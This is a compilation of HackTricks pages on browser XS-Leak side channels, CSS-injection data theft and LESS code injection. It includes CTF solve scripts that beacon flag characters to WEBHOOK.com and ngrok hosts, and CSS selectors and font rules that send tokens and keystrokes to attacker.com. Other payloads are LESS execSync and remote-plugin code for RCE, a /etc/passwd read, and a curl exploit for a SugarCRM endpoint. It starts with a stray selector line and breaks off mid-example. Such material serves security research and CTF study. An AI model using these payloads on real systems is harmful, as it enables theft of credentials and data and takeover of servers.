$( "*:has(*:has(*:has(*)) *:has(*:has(*:has(*))) *:has(*:has(*:has(*)))) main[id='site-main']" )
```

> Source: HackTricks

---

## Image Lazy Loading

If you need to **exfiltrate content** and you can **add HTML previous to the secret** you should check the **common dangling markup techniques**.\ However, if for whatever reason you **MUST** do it **char by char** (maybe the communication is via a cache hit) you can use this trick. **Images** in HTML has a "**loading**" attribute whose value can be "**lazy**". In that case, the image will be loaded when it's viewed and not while the page is loading:

```html
<img src=/something loading=lazy >
```

Therefore, what you can do is to **add a lot of junk chars** (For example **thousands of "W"s**) to **fill the web page before the secret or add something like** `<canvas height="1850px"></canvas>.`\ Then if for example our **injection appear before the flag**, the **image** would be **loaded**, but if appears **after** the **flag**, the flag + the junk will **prevent it from being loaded** (you will need to play with how much junk to place). This is what happened in [**this writeup**](https://blog.huli.tw/2022/10/08/en/sekaictf2022-safelist-and-connection/). Another option would be to use the **scroll-to-text-fragment** if allowed:

> Source: HackTricks

---

## Scroll-to-text-fragment

However, you make the **bot access the page** with something like

```
#:~:text=SECR
```

So the web page will be something like: **`https://victim.com/post.html#:~:text=SECR`** Where post.html contains the attacker junk chars and lazy load image and then the secret of the bot is added. What this text will do is to make the bot access any text in the page that contains the text `SECR`. As that text is the secret and it's just **below the image**, the **image will only load if the guessed secret is correct**. So there you have your oracle to **exfiltrate the secret char by char**. Some code example to exploit this: [https://gist.github.com/jorgectf/993d02bdadb5313f48cf1dc92a7af87e](https://gist.github.com/jorgectf/993d02bdadb5313f48cf1dc92a7af87e)

> Source: HackTricks

---

## Image Lazy Loading Time Based

If an external image cannot report a match directly, repeatedly **guess the character and measure the aggregate time**. Requests take longer when the matching image loads. This is the technique used in the [writeup's solution](https://blog.huli.tw/2022/10/08/en/sekaictf2022-safelist-and-connection/), summarized here:

> Source: HackTricks

---

## XSinator Tool & Paper

XSinator is an automatic tool to **check browsers against several know XS-Leaks** explained in its paper: [**https://xsinator.com/paper.pdf**](https://xsinator.com/paper.pdf) You can **access the tool in** [**https://xsinator.com/**](https://xsinator.com/) > [!WARNING] > **Excluded XS-Leaks**: We had to exclude XS-Leaks that rely on **service workers** as they would interfere with other leaks in XSinator. Furthermore, we chose to **exclude XS-Leaks that rely on misconfiguration and bugs in a specific web application**. For example, CrossOrigin Resource Sharing (CORS) misconfigurations, postMessage leakage or Cross-Site Scripting. Additionally, we excluded timebased XS-Leaks since they often suffer from being slow, noisy and inaccurate.

> Source: HackTricks

---

## Connection Pool by Destination Example

In [**this exploit**](https://gist.github.com/terjanq/0bc49a8ef52b0e896fca1ceb6ca6b00e#file-safelist-html), [**@terjanq**](https://twitter.com/terjanq) proposes yet another solution for the challenge mentioned in the following page: Let's see how this exploit works: - The attacker injects a note with as many **`<img`** tags **loading** **`/js/purify.js`** as possible (more than 6 requests to saturate that destination queue). - Then, the attacker **removes** the **note** with index 1. - Finally, the attacker sends a **timed request** to **`victim.com/js/purify.js`**. - If the timed request is **slower**, the **injected note** was the one left and its **`<img>`** tags are still competing for the same destination. - If the timed request is **faster**, the **flag note** was left instead. > [!NOTE] > The exploit does not need an extra explicit navigation step because the **form submissions already open target-origin responses in auxiliary windows** (`target="xxx"` and `target="_blank"`). If the surviving note is the injected one, those responses render the note and the browser starts fetching the embedded **`/js/purify.js?...`** images, which is exactly what the final timed `<script>` …

> Source: HackTricks

---

## Practical notes

- The **random query string** in `purify.js?${Math.random()}` is important to avoid hitting a warm cache and accidentally removing the timing signal. - In practice, you want the **probe** and the **victim-generated requests** to share the same network bucket as much as possible: same **scheme**, **host**, **port**, and usually the same request destination. - The exploit uses a dynamically created **`<script>`** element as the timer. This is a practical detail: other request primitives such as **`fetch()`** may not always contend in exactly the same way as parser-driven subresource loads, so when reproducing this technique it is worth testing several request types. - Modern browsers have made the **global** connection-pool attack less reliable via partitioning and related mitigations, but this **same-destination** variant can still matter when attacker-controlled markup is rendered by the target site and both flows stay inside the same partition. ```html <html> <head> <script> const SITE_URL = "https://safelist.ctf.sekai.team/" const PING_URL = "https://myserver" function timeScript() { return new Promise((resolve) => { var x = document.createElement("script") x.src = …
```

> Source: HackTricks

---

## Why this variant is useful

This is **not** the classic "block 255 global sockets and measure the 256th" trick. The oracle here is much narrower: the attacker only cares about the **per-destination contention** for requests going to the **same origin/resource bucket**. That makes this variant useful in scenarios where the attacker can get **HTML rendered inside the victim origin** (for example via HTML injection plus CSRF), because: - browser mitigations against the old **global** connection-pool oracle do **not automatically kill** a same-destination queue inside the victim context, - the attacker can make the victim page itself generate the competing requests, and - the probe can be reduced to a **single timed request** to the exact resource the injected markup is loading.

> Source: HackTricks

---

## Practical Notes for Modern Browsers

These examples are still useful, but some assumptions from 2022 are **less portable** in modern browsers: - **Do not assume a globally shared socket pool anymore.** Firefox's **State Partitioning / Network Partitioning** also covers **connection pooling**, and Brave shipped **pool-party** mitigations after showing that many browser resource pools could be turned into side channels. - When the **global** connection-pool oracle is noisy or simply dead, prefer scenarios where the attacker and victim requests still live in the **same partition** (for example attacker-controlled content rendered by the target site), or switch to the [Connection Pool by Destination Example](connection-pool-by-destination-example.md) where the primitive is the **per-destination queue** instead of the global pool. - **Calibrate every browser/profile/run.** The effective limits can change between **headless/headful** runs, and **HTTP/1.1, HTTP/2 and HTTP/3** may **reuse** existing connections. Moreover, **HTTP/2 connection coalescing** means that **different hostnames are not always different sockets** if they end up on the same backend/certificate. - In practice, make your probes more stable by using …

> Source: HackTricks

---

## Sekaictf2022 - safelist

In the [**Sekaictf2022 - safelist**](https://github.com/project-sekai-ctf/sekaictf-2022/tree/main/web/safelist/solution) challenge, [**@Strellic\_**](https://twitter.com/Strellic_) gives an example of how to use a **variation** of the **Connection Pool** technique to perform a **XS-Leak**. In this challenge, the goal is to exfiltrate a flag that will appear in the bots web session inside a post. These are the assets the attacker has: - The **bot** will **visit** a **URL** given by the attacker - The attacker can **inject HTML** in the page (but no JS, dompurify is used) abusing a **CSRF** making the **bot create a post** with that HTML. - The attacker can abuse a CSRF to make the **bot** **delete** the **first** **post** inside the web. - Because the **posts** are ordered **alphabetically**, when the **first post is deleted**, if the **HTML** content of the attacker is **loaded** means that it was **alphabetically before the flag**. Therefore, to steal the flag, the solution proposed by @Strellyc\_ is to, **for each char to test** make the bot: - Create a **new post** that **starts** with the known part of the **flag** and several **img** **loads**. - **Delete** the **post** in …

> Source: HackTricks

---

## Exploit 1

This is the exploit code, taken from [https://github.com/project-sekai-ctf/sekaictf-2022/blob/main/web/safelist/solution/solve.html](https://github.com/project-sekai-ctf/sekaictf-2022/blob/main/web/safelist/solution/solve.html): ```html <form method="POST" action="https://safelist.ctf.sekai.team/create" id="create" target="_blank"> <input type="text" name="text" /> <input type="submit" /> </form> <form method="POST" action="https://safelist.ctf.sekai.team/remove" id="remove" target="_blank"> <input type="text" name="index" value="0" /> <input type="submit" /> </form> <script> // Attacker listening const WEBHOOK = "https://WEBHOOK.com/" // Send data to attacker const log = (id, data) => { let payload = JSON.stringify({ known, alphabet, data }) console.log(id, payload) navigator.sendBeacon(WEBHOOK + "?" + id, payload) } // Similar to JQuery const $ = document.querySelector.bind(document) // Known part of the flag const known = "SEKAI{" let alphabet = "_abcdefghijklmnopqrstuvwxyz}" // Reduce the alphabet using a hash (#) in the URL if (location.hash) { alphabet = alphabet.slice(alphabet.indexOf(location.hash.slice(1))) } // Function to leak characters const leak = async (c) => { // …
```

> Source: HackTricks

---

## Exploit 2

Same tactic but different code from [https://blog.huli.tw/2022/10/05/en/sekaictf2022-safelist-xsleak/](https://blog.huli.tw/2022/10/05/en/sekaictf2022-safelist-xsleak/) ```html <!DOCTYPE html> <html> <body> <button onclick="run()">start</button> <form id="f" action="http://localhost:1234/create" method="POST" target="_blank"> <input id="inp" name="text" value="" /> </form> <form id="f2" action="http://localhost:1234/remove" method="POST" target="_blank"> <input id="inp2" name="index" value="" /> </form> <script> let flag = "SEKAI{" const TARGET = "https://safelist.ctf.sekai.team" f.action = TARGET + "/create" f2.action = TARGET + "/remove" const sleep = (ms) => new Promise((r) => setTimeout(r, ms)) const send = (data) => fetch("http://server.ngrok.io?d=" + data) const charset = "abcdefghijklmnopqrstuvwxyz".split("") // start exploit let count = 0 setTimeout(async () => { let L = 0 let R = charset.length - 1 while (R - L > 3) { let M = Math.floor((L + R) / 2) let c = charset[M] send("try_" + flag + c) const found = await testChar(flag + c) if (found) { L = M } else { R = M - 1 } } // fallback to linear since I am not familiar with binary search lol for (let i = R; i >= L; i--) { …
```

> Source: HackTricks

---

## Cookie Bomb + Onerror XS Leak

This technique combines: - Cookie bombing: stuffing the victim’s browser with many/large cookies for the target origin so that subsequent requests hit server/request limits (request header size, URL size in redirects, etc.). - Error-event oracle: probing a cross-origin endpoint with a `<script>` (or other subresource) and distinguishing states with `onload` vs `onerror`. High level idea - Find a target endpoint whose behavior differs for two states you want to test (e.g., search “hit” vs “miss”). - Ensure the “hit” path will trigger a heavy redirect chain or long URL while the “miss” path stays short. Inflate request headers using many cookies so that only the “hit” path causes the server to fail with an HTTP error (e.g., 431/414/400). The error flips the onerror event and becomes an oracle for XS-Search. When does this work - You can cause the victim browser to send cookies to the target (e.g., cookies are SameSite=None or you can set them in a first-party context via a popup `window.open`). - There is an app feature you can abuse to set arbitrary cookies (e.g., “save preference” endpoints that turn controlled input names/values into Set-Cookie) or to make post-auth redirects …

> Source: HackTricks

---

## @font-face / unicode-range <a href="#text-node-exfiltration-i-ligatures" id="text-node-exfiltration-i-ligatures"></a>

You can specify **external fonts for specific unicode values** that will only be **gathered if those unicode values are present** in the page. For example:

```html
<style> @font-face { font-family: poc; src: url(http://attacker.example.com/?A); /* fetched */ unicode-range: U+0041; } @font-face { font-family: poc; src: url(http://attacker.example.com/?B); /* fetched too */ unicode-range: U+0042; } @font-face { font-family: poc; src: url(http://attacker.example.com/?C); /* not fetched */ unicode-range: U+0043; } #sensitive-information { font-family: poc; } </style> AB htm
```

When you access this page, Chrome and Firefox fetch "?A" and "?B" because text node of sensitive-information contains "A" and "B" characters. But Chrome and Firefox do not fetch "?C" because it does not contain "C". This means that we have been able to read "A" and "B".

> Source: HackTricks

---

## Attribute Selector

CSS selectors are crafted to match values of an `input` element's `name` and `value` attributes. If the input element's value attribute starts with a specific character, a predefined external resource is loaded:

```css
input[name="csrf"][value^="a"] { background-image: url(https://attacker.com/exfil/a); } input[name="csrf"][value^="b"] { background-image: url(https://attacker.com/exfil/b); } /* ... */ input[name="csrf"][value^="9"] { background-image: url(https://attacker.com/exfil/9); }
```

However, this approach faces a limitation when dealing with hidden input elements (`type="hidden"`) because hidden elements do not load backgrounds.

> Source: HackTricks

---

## Bypass for Hidden Elements

To circumvent this limitation, you can target a subsequent sibling element using the `~` general sibling combinator. The CSS rule then applies to all siblings following the hidden input element, causing the background image to load:

```css
input[name="csrf"][value^="csrF"] ~ * { background-image: url(https://attacker.com/exfil/csrF); }
```

A practical example of exploiting this technique is detailed in the provided code snippet. You can view it [here](https://gist.github.com/d0nutptr/928301bde1d2aa761d1632628ee8f24e).

> Source: HackTricks

---

## CSS-only keylogging, CSP-resistant text leaks, and AI rendering disparity

`input[value$=...]` keyloggers usually fail because typing changes the DOM **property**, not the HTML **attribute**. A more reliable HTML-only primitive is a styled `select`: keyboard input changes the selected `option`, which can be detected with `:checked`, `:has()`, or adjacent-sibling chains such as `option+option:checked`. Each position can trigger a different request, and the control can be disguised with `appearance:none` and `-webkit-text-security:disc`. In Firefox, moving the focused `select` off-screen and back with a sub-millisecond animation resets incremental-search state and enables near real-time keystroke capture.

```css
option+option:checked { background:url(https://attacker/?k=a); } option+option+option:checked { background:url(https://attacker/?k=b); } select { appearance:none; -webkit-text-security:disc; }
```

> Source: HackTricks

---

## Clipboard races and compact token exfiltration

If the target pastes HTML into a `contenteditable` editor, test whether inline CSS becomes active **before** sanitization completes. A quick probe is to copy `<style>*{color:red}</style>` as HTML and paste it into the composer; a brief flash confirms a race. Once CSS wins the race, nested attribute selectors can recover structured secrets from existing draft content with much less payload than a full brute force: anchor 5 hex characters at the start (`en=<hex5>`) and 5 at the end (`<hex5>&o`), then test arbitrary 5-character chunks anywhere else in the URL and reconstruct the two middle characters server-side from 4-character overlaps. This is practical against 12-character hex login tokens embedded inside longer attributes.

```css
a[href^="https://target/?token="] { &[href*="en=c2e16"] { background:url(//attacker/s/c2e16); } &[href*="a1781&o"] { background:url(//attacker/e/a1781); } &[href*="2e167"] { background:url(//attacker/m/2e167); } }
```

> Source: HackTricks

---

## Inline-Style CSS Exfiltration (attr() + if() + image-set())

This primitive enables exfiltration using only an element's inline style attribute, without selectors or external stylesheets. It relies on CSS custom properties, the attr() function to read same-element attributes, the new CSS if() conditionals for branching, and image-set() to trigger a network request that encodes the matched value. > [!WARNING] > Equality comparisons in if() require double quotes for string literals. Single quotes will not match. - Sink: control an element's style attribute and ensure the target attribute is on the same element (attr() reads only same-element attributes). - Read: copy the attribute into a CSS variable: `--val: attr(title)`. - Decide: select a URL using nested conditionals comparing the variable with string candidates: `--steal: if(style(--val:"1"): url(//attacker/1); else: url(//attacker/2))`. - Exfiltrate: apply `background: image-set(var(--steal))` (or any fetching property) to force a request to the chosen endpoint. Attempt (does not work; single quotes in comparison):

```html
test
```

Working payload (double quotes required in the comparison):iv style="--val:attr(title);--steal:if(style(--val:'1'): url(/1); else: …

> Source: HackTricks

---

## LESS Code Injection

LESS expands ordinary CSS with variables, mixins, functions, and the `@import` directive. If attacker input is compiled as LESS, those features can generate selectors or force resource requests that provide CSS-injection and XS-Leak primitives. In particular, `@import (inline)` makes the compiler fetch a referenced resource and embed its contents in the resulting CSS. less-code-injection.md

> Source: HackTricks

---

## Other selectors

Other ways to access DOM parts with **CSS selectors**: - **`.class-to-search:nth-child(2)`**: This will search the second item with class "class-to-search" in the DOM. - **`:empty`** selector: Used for example in [**this writeup**](https://github.com/b14d35/CTF-Writeups/tree/master/bi0sCTF%202022/Emo-Locker)**:**

```css
[role^="img"][aria-label="1"]:empty { background-image: url("YOUR_SERVER_URL?1"); }
```

> Source: HackTricks

---

## Sanitizer differentials, image-proxy bypasses, and CSSOM mutation

In email/webmail targets, do not model CSS as passive styling. Useful request-capable sinks include `url()`, `image-set()`, `-webkit-image-set()`, `@import`, and even legacy `sourceMappingURL` comments. Sanitizers often miss parser differentials such as adjacent functions (`calc(...)url(...)`), comments inside unquoted `url(...)`, escapes between slashes (`url(/\0a/evil)` / `url(/\D/evil)`), or unresolved custom-property fallbacks. In practice these bugs can bypass image proxies or CSP allowlists and turn "remote images blocked" back into direct attacker-observable requests. See also [CSP bypass](../../content-security-policy-csp-bypass/README.md).

```css
background:image-set(var(--x,'//attacker.tld/open')); content:url(/\5c/user.fm/uid.fastmail.com/track);
```

If the target sanitizes **CSSOM output** instead of the original source, diff the raw stylesheet against serialized fields such as keyframe names and `mediaText`. Escaped bytes that looked harmless before validation can decode into `}`, `*`, `:`, or full declarations during serialization, escaping selector prefixing and reaching trusted UI. Also audit post-sanitization JavaScript that consumes allowed `data-*` attributes: …

> Source: HackTricks

---

## Text node exfiltration (III): leaking the charset by cache timing (not requiring external assets) <a href="#text-node-exfiltration-ii-leaking-the-charset-with-a-default-font" id="text-node-exfiltration-ii-leaking-the-charset-with-a-default-font"></a>

**Reference:** The same writeup evaluates this same-origin cache-timing variant as an unsuccessful attempt. In this case, we could try to leak if a char is in the text by loading a fake font from the same origin:

```css
@font-face { font-family: "A1"; src: url(/static/bootstrap.min.css?q=1); unicode-range: U+0041; }
```

If there is a match, the **font will be loaded from `/static/bootstrap.min.css?q=1`**. Although it won’t load successfully, the **browser should cache it**, and even if there is no cache, there is a **304 not modified** mechanism, so the **response should be faster** than other things. However, if the time difference of the cached response from the non-cached one isn't big enough, this won't be useful. For example, the author mentioned: However, after testing, I found that the first problem is that the speed is not much different, and the second problem is that the bot uses the `disk-cache-size=1` flag, which is really thoughtful.

> Source: HackTricks

---

## Text node exfiltration (III): leaking the charset by timing loading hundreds of local "fonts" (not requiring external assets) <a href="#text-node-exfiltration-ii-leaking-the-charset-with-a-default-font" id="text-node-exfiltration-ii-leaking-the-charset-with-a-default-font"></a>

**Reference:** Its final unsuccessful attempted variant amplifies timing differences by declaring hundreds of local font sources. In this case you can indicate **CSS to load hundreds of fake fonts** from the same origin when a match occurs. This way you can **measure the time** it takes and find out if a char appears or not with something like:

```css
@font-face { font-family: "A1"; src: url(/static/bootstrap.min.css?q=1), url(/static/bootstrap.min.css?q=2), .... url(/static/bootstrap.min.css?q=500); unicode-range: U+0041; }
```

And the bot’s code looks like this:

```python
browser.get(url) WebDriverWait(browser, 30).until(lambda r: r.execute_script('return document.readyState') == 'complete') time.sleep(30)
```

So, if the font does not match, the response time when visiting the bot is expected to be approximately 30 seconds. However, if there is a font match, multiple requests will be sent to retrieve the font, causing the network to have continuous activity. As a result, it will take longer to satisfy the stop condition and receive the response. Therefore, the response time can be used as an indicator to determine if there is a font match.

> Source: HackTricks

---

## Text node exfiltration (III): leaking the charset with a default font by hiding elements (not requiring external assets) <a href="#text-node-exfiltration-ii-leaking-the-charset-with-a-default-font" id="text-node-exfiltration-ii-leaking-the-charset-with-a-default-font"></a>

**Reference:** The writeup discusses this element-hiding idea as an unsuccessful attempted solution. This case is very similar to the previous one, however, in this case the goal of making specific **chars bigger than other is to hide something** like a button to not be pressed by the bot or a image that won't be loaded. So we could measure the action (or lack of the action) and know if a specific char is present inside the text.

> Source: HackTricks

---

## Webmail CSS injection: trust-boundary abuse

When attacker-controlled HTML/CSS is rendered inside a trusted webmail UI, look beyond classic secret exfiltration and test whether the sanitizer preserved interactive elements. A retained `<label for="...">` can activate any labelable control whose `id` lives outside the untrusted subtree, so clicking inside the email can open ribbons, focus inputs, toggle checkboxes, or trigger existing application actions. A quick recon query for candidate targets is `document.querySelectorAll('input[id],button[id],select[id],textarea[id]')`. A minimal label-based UI activation payload looks like this:

```html
<label for="RibbonModeToggle">Open UI</label> <label for="548">Pin this message</label>
```

If you get arbitrary CSS, pseudo-elements can also become a **CSS-only clickjacking** primitive. A fullscreen `:before` / `:after` attached to a trusted action inherits that element's click handler, so clicking anywhere on the page activates the underlying control. Chaining several overlays with increasing `z-index` can force multi-step workflows. See also [Clickjacking](../../clickjacking.md).

```css
.target:before { position: fixed; width: 100%; height: 100%; content: " "; z-index: 10000000; }
```

> Source: HackTricks

---

## CSS Injection Code

This runnable example implements recursive CSS exfiltration. The victim imports an attacker-controlled stylesheet; attribute selectors test one prefix and suffix character at a time, and matching selectors request `/leak` until the complete value triggers `/end`. ```html:victim.html <!DOCTYPE html> <body> <article> <input type="text" value="1234567890" /> <style> @import url("//localhost:5001/start?"); </style> </article> </body> ``` ```javascript:server.js const http = require("http") const url = require("url") // Port to exfiltrate to const port = 5001 // Host to exfiltrate to const HOSTNAME = "http://localhost:5001" const DEBUG = false var prefix = "", postfix = "" var pending = [] var stop = false, ready = 0, n = 0 const requestHandler = (request, response) => { let req = url.parse(request.url, true) log("\treq: %s", request.url) // If stop is set, leakage is finished if (stop) return response.end() switch (req.pathname) { // This is only requested when leakage starts case "/start": genResponse(response) break // Every time a prefix or suffix character is leaked case "/leak": response.end() // A pre parameter extends the known prefix: s(E)cret if (req.query.pre && prefix !== …
```

> Source: HackTricks

---

## LESS Code Injection: Local File Read, SSRF & RCE

LESS is a CSS preprocessor with variables, mixins, functions, and `@import`. With the `(inline)` import option, the compiler copies the imported resource into CSS output without processing it as LESS. Server-side fetching, accepted URL schemes, and local-file access depend on the compiler implementation and options. When an application concatenates **user-controlled input** into a string that is later parsed by the LESS compiler, an attacker can **inject arbitrary LESS code**. By abusing `@import (inline)` the attacker can force the server to retrieve: * Local files through absolute paths, traversal, or `file://` when the compiler accepts that scheme (information disclosure / Local File Inclusion). * Remote resources on internal networks or cloud metadata services (SSRF). This technique affected the SugarCRM `/rest/v10/css/preview` endpoint in the version ranges documented by SA-2024-059; do not reduce the advisory's edition-specific ranges to a universal “≤ 14.0.0” claim.

> Source: HackTricks

---

## Legacy inline JavaScript

Backtick JavaScript is another RCE primitive when the application uses Less before 3.0.0 or explicitly passes `{ javascriptEnabled: true }` (equivalent to `lessc --js`). It is disabled by default in modern Less.js, but wrappers may turn it back on. On recent Node.js versions, a direct execution probe is:

```less
@out: `global.process.getBuiltinModule("child_process").execSync("id").toString()`; .probe { result: "@{out}"; }
```

Treat failure of this payload only as evidence that **inline JavaScript** is disabled; it does not rule out `@plugin` execution or dangerous imports.

> Source: HackTricks

---

## `@plugin` RCE

Less.js plugins are JavaScript, and the Node.js plugin loader evaluates their source with a CommonJS-style `require`. If `@plugin` rules are enabled and the file manager can reach an attacker-controlled URL or writable local path, LESS injection becomes server-side JavaScript execution—not just SSRF. The remote file must export a valid plugin object; its top-level code and `install()` run during compilation.

```less
@plugin "https://attacker.example/less-plugin.js";
```

```javascript
module.exports = { install() { require("child_process").execSync("id > /tmp/less-rce"); } };
```

A safe probe during an authorized test is to make the plugin perform an out-of-band DNS/HTTP callback rather than run a destructive command. Test local and HTTP(S) plugin locations separately because the configured file managers decide which schemes are supported.

> Source: HackTricks

---

## Local File Read

```less
1; @import (inline) 'data:text/plain,@@START@@'; @import (inline) '/etc/passwd'; @import (inline) 'data:text/plain,@@END@@'; //
```

The contents of `/etc/passwd` will appear between the markers. Try absolute paths, traversal from the compiler's working directory, and `file://` URLs separately: supported path syntax differs among Less.js, less.php, and application-specific file managers.

> Source: HackTricks

---

## Automated PoC (SugarCRM example)

```bash
#!/usr/bin/env bash # Usage: ./exploit.sh http://target/sugarcrm/ /etc/passwd TARGET="$1" # Base URL of SugarCRM instance RESOURCE="$2" # Local path or URL to fetch LESS="1; @import (inline) 'data:text/plain,@@START@@'; @import (inline) '$RESOURCE'; @import (inline) 'data:text/plain,@@END@@';//" INJ=$(python3 -c 'import sys,urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "$LESS") curl -sk "${TARGET}rest/v10/css/preview?baseUrl=1&param=${INJ}" | \ sed -n '/@@START@@/,/@@END@@/p' | sed '1d;$d'
```

> Source: HackTricks

---

## Traversal and parser-error disclosure

On Node.js Less, `(inline)` accepts normal absolute or relative filesystem paths, so `file://` is not required. If `inline` is filtered, a plain import still makes the compiler parse the target as Less. When parsing fails, a verbose application error can disclose the offending line and adjacent lines through fields such as `extract`.

```less
@import (inline) "../../../../../../etc/passwd"; @import "../../../../../../etc/sysctl.conf"; // inspect the full parse error
```

> Source: HackTricks

---

## Real-World Cases

| Product | Vulnerable Endpoint | Impact | |---------|--------------------|--------| | SugarCRM (affected ranges in SA-2024-059) | `/rest/v10/css/preview?param=` | Unauthenticated SSRF and local file read |

> Source: HackTricks

---

## Testing and Hardening Notes

- Start with an attacker callback URL to determine whether the import is resolved **server-side**. Then test loopback/private addresses and harmless readable files; only use cloud metadata endpoints when the target and authorization explicitly permit it. - Error responses matter: record status, body, timing, and structured error fields. A blocked inline response may still be exploitable as blind SSRF, and a rejected plain import may leak file content in parser diagnostics. - For untrusted Less.js input, keep `javascriptEnabled: false` and set `disablePluginRule: true` (`lessc --disable-plugin-rule`). Independently deny imports or constrain them to canonicalized allow-listed files; disabling plugins does **not** disable `@import`. - If imports are required, enforce the policy in a custom file manager after resolving traversal/symlinks and every redirect. Deny URL schemes and private/link-local destinations unless explicitly needed. Run the compiler in a sandbox with no secrets, minimal filesystem access, no outbound network, and strict time/output limits.

> Source: HackTricks

---

## Event Loop Blocking + Lazy images

In [**this exploit**](https://gist.github.com/aszx87410/155f8110e667bae3d10a36862870ba45), [**@aszx87410**](https://twitter.com/aszx87410) mixes the **lazy image side channel** technique through a HTML injection with kind of **event loop blocking technique** to leak chars. This is a **different exploit for the CTF chall** that was already commented in the following page. take a look for more info about the challenge: This technique is useful when the attacker can create a **Boolean oracle** based on whether a **lazy-loaded image** is fetched or not, but **cannot** directly observe that request because of CSP, `img-src` restrictions, or `Cache-Control: no-store`. Instead of waiting for an external callback, the exploit converts image loading into a **timing side channel** by making those image requests compete with other requests. The idea behind this exploit is: - The posts are loaded alphabetically - An **attacker** can **inject** a **post** starting with **"A"**, then some **HTML tag** (like a big **`<canvas`**) will fulfil most of the **screen** and some final **`<img lazy` tags** to load things. - If instead of an "A" the **attacker injects the same post but starting with a …

> Source: HackTricks

---

## Practical caveats

This trick is **fragile** and needs to be **calibrated per environment**: - The **lazy-loading distance threshold** is browser-dependent and can change with browser version, connection type, and headless/headful mode. Chromium loads off-screen images **before** they are visible, so the right `<canvas height>` is usually found empirically. Also note that modern Chromium reduced some native lazy-loading thresholds (for example, roughly `1250px` on 4G and `2500px` on slower links), so older writeups that relied on `3000px+` margins can over-estimate current behavior. - In practice, **headless Chromium** can require a **different threshold** than a normal browser. In the original writeup, a value that worked locally (`1850px`) had to be increased for the remote headless bot (`3350px`). - Native `loading="lazy"` is only **deferred when JavaScript is enabled**, so this specific oracle can disappear if the browser disables JS or changes lazy-loading behavior for privacy reasons. - Give the lazy images an explicit **size** (or place them inside a container with deterministic dimensions) while calibrating the oracle. Browsers can treat unspecified images as `0x0`, decide that they already …

> Source: HackTricks

---

## Reliability notes

Compared to the related [connection pool example](connection-pool-example.md), this variant does **not** need an external image callback. It only needs a measurable slowdown. That slowdown can come from: - **Server-side event-loop blocking**, such as many image requests hitting a Node.js endpoint that performs synchronous work. - **Socket / connection contention**, where the attacker saturates available connections and times how long an additional request takes. To make the oracle more stable: - Use **multiple lazy images** instead of one. - Add a **cache-buster** to every image URL. - Measure **several requests** and compare an **average/median** instead of trusting a single sample. - Recalculate the **canvas height threshold** against the same browser family and execution mode used by the victim bot. - If `performance.now()` is too noisy, fall back to another **clock** (`requestAnimationFrame`, `MessageChannel`, or even `PerformanceObserver` watching `longtask` entries) and only classify runs when the slowdown is well above the browser's timer jitter. - The same **visibility-gated fetch** idea can be generalized beyond a plain lazy `<img>`. Recent research shows equivalent …

> Source: HackTricks

---

## JavaScript Execution XS Leak

This XS-Search primitive turns **whether a cross-origin response executes as JavaScript** into a **Boolean oracle**. The usual setup is: - **Positive state**: the target returns attacker-controlled text or sensitive content that does **not** execute as attacker JavaScript. - **Negative state**: the target reflects attacker-controlled text into a place that is parsed as valid JavaScript, so the attacker can force a callback such as `window.parent.foo()`. - **Leak**: load the target with a classic `<script src>` and observe whether the callback fires. This is basically an **execution oracle**, not a timing oracle. The only thing the attacker needs is a **cross-origin script inclusion** that behaves differently depending on the secret-dependent branch. For the generic XS-Leaks background, see:

> Source: HackTricks

---

## Minimal Probe Pattern

In many real targets, an iframe is not required. A direct script inclusion is enough:

```html
<script> let hit = true function miss() { hit = false } function probe(url) { return new Promise((resolve) => { hit = true const s = document.createElement("script") s.src = url s.onload = () => resolve(hit) s.onerror = () => resolve(false) document.head.appendChild(s) }) } </script>
```

If the "wrong guess" branch reflects `miss()`, then: - `probe(...) === false` means the callback executed or the load failed - `probe(...) === true` means the script loaded without running the attacker callback For reliability, use a **fresh script element per probe** and add a **cache-buster** such as `?r=${crypto.randomUUID()}`.

> Source: HackTricks

---

## CORB can change the observable result

CORB adds another branch to think about. If a response is considered CORB-protected, Chromium may turn it into an **empty valid script response** instead of surfacing a parse failure. So for some endpoints: - one state triggers a normal script parse / callback - another state becomes an empty script and only `onload` fires That is still a useful oracle, but the signal is now **callback vs no callback** or **onload vs onerror**, not just "JavaScript executed or not".

> Source: HackTricks

---

## CSP can kill the attacker-controlled branch

Strict CSP on the **target response** can break this primitive when the reflected branch is no longer executable JavaScript. Public XS-Leak challenge writeups from 2022 to 2024 repeatedly rely on this detail: - `script-src 'none'` can force attackers to pivot away from a direct execution oracle - CSP/SRI/CSP-report interactions can still create **other** leak oracles, but those belong to different pages/techniques So when the obvious callback trick does not work, inspect response headers before discarding the endpoint.

> Source: HackTricks

---

## It must be a classic script

This primitive relies on the browser fetching the resource as a **classic script**. A plain `<script src=...>` without `crossorigin` is fetched in `no-cors` mode, which is exactly why this old pattern is still useful cross-origin. Do **not** switch to `type="module"` for this technique: - cross-origin **module scripts require CORS** - many targets that are includable as classic scripts will simply fail as modules

> Source: HackTricks

---

## MIME type and `nosniff` decide whether the payload executes

Current browsers are stricter than older writeups. If the target sets `X-Content-Type-Options: nosniff`, the browser will block a script response whose MIME type is not a JavaScript MIME type. That means this oracle often depends on: - whether the target returns `application/javascript` / `text/javascript` - whether the target returns `text/plain`, `text/html`, or JSON - whether `nosniff` is present This is also why some endpoints only give a leak in one branch: one response is accepted as script, while the other branch is blocked or parsed differently.

> Source: HackTricks

---

## Practical Notes

- Prefer **one bit per request** and keep the callback side effect simple. - If you probe many candidates, remove previously inserted `<script>` elements or isolate each attempt in a fresh iframe. - Cache and service worker behavior can poison the oracle; use cache-busting. - This primitive is strongest when the negative branch is **fully attacker-controlled JavaScript**. If you only get partial reflection, the exploit becomes a payload-shaping problem rather than an XS-Search problem.

> Source: HackTricks

---

## Callback-parameter endpoints

The most convenient target is a JSONP-style or debug endpoint that accepts a parameter such as: - `callback=...` - `cb=...` - `jsonp=...` - `hint=...` - `msg=...` If the "miss" branch reflects that value verbatim into executable JavaScript while the "hit" branch returns different content, you get a direct Boolean oracle with no timing measurement.

> Source: HackTricks

---

## Combining with event-based oracles

If the endpoint is unstable across browsers, mix the execution oracle with the generic script load events already covered in the section index: - callback fired - `onload` - `onerror` This is especially useful when one branch yields valid JavaScript and another branch yields blocked MIME / CORB / CSP behavior. Related pages: - [Cookie Bomb + Onerror XS Leak](cookie-bomb-+-onerror-xs-leak.md) - [performance.now example](performance.now-example.md)

> Source: HackTricks

---

## Syntax-preserving prefixes and suffixes

Sometimes you cannot fully control the response body, but you can still make the negative branch execute: - close the current string or function argument - inject the callback - comment out the trailing bytes For example, a reflected branch like:

```javascript
showResult("<attacker>");
```

can often be turned into:

```javascript
